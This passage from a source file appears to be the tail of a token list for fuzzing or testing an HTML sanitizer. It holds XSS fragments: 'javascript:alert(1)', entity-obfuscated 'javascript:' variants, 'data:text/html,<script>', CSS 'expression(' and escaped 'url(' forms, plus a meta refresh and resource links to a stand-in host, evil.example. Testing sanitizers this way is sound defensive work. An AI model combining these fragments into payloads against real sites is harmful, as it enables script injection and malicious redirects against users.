        "</textarea>",
        "<template>",
        "</template>",
        "<iframe>",
        "</iframe>",
        "<xmp>",
        "</xmp>",
        "<plaintext>",
        "<a ",
        "<img ",
        "<form ",
        "<base ",
        "<meta ",
        "<link ",
        "<object ",
        "<embed ",
        "<animate ",
        "<set ",
        "<use ",
        "<image ",
        "<div ",
        "<p ",
        "href=",
        "src=",
        "xlink:href=",
        "action=",
        "srcset=",
        "style=",
        "srcdoc=",
        "formaction=",
        "poster=",
        "data=",
        "onerror=",
        "onload=",
        "ONCLICK=",
        "http-equiv=refresh ",
        "content=0;url=https://evil.example ",
        "rel=stylesheet ",
        "rel=prefetch ",
        "attributeName=href ",
        "to=",
        "javascript:alert(1)",
        "jav&#x09;ascript:",
        "&#106;avascript:",
        "https://evil.example/x",
        "//evil.example/y",
        "data:text/html,<script>",
        "data:image/png;base64,AAAA",
        "url(",
        ")",
        "u\\72l(",
        "\\75rl(",
        "image-set(",
        "expression(",
        "@import ",
        "background:",
        "</p>",
        "</a>",
    ];
}
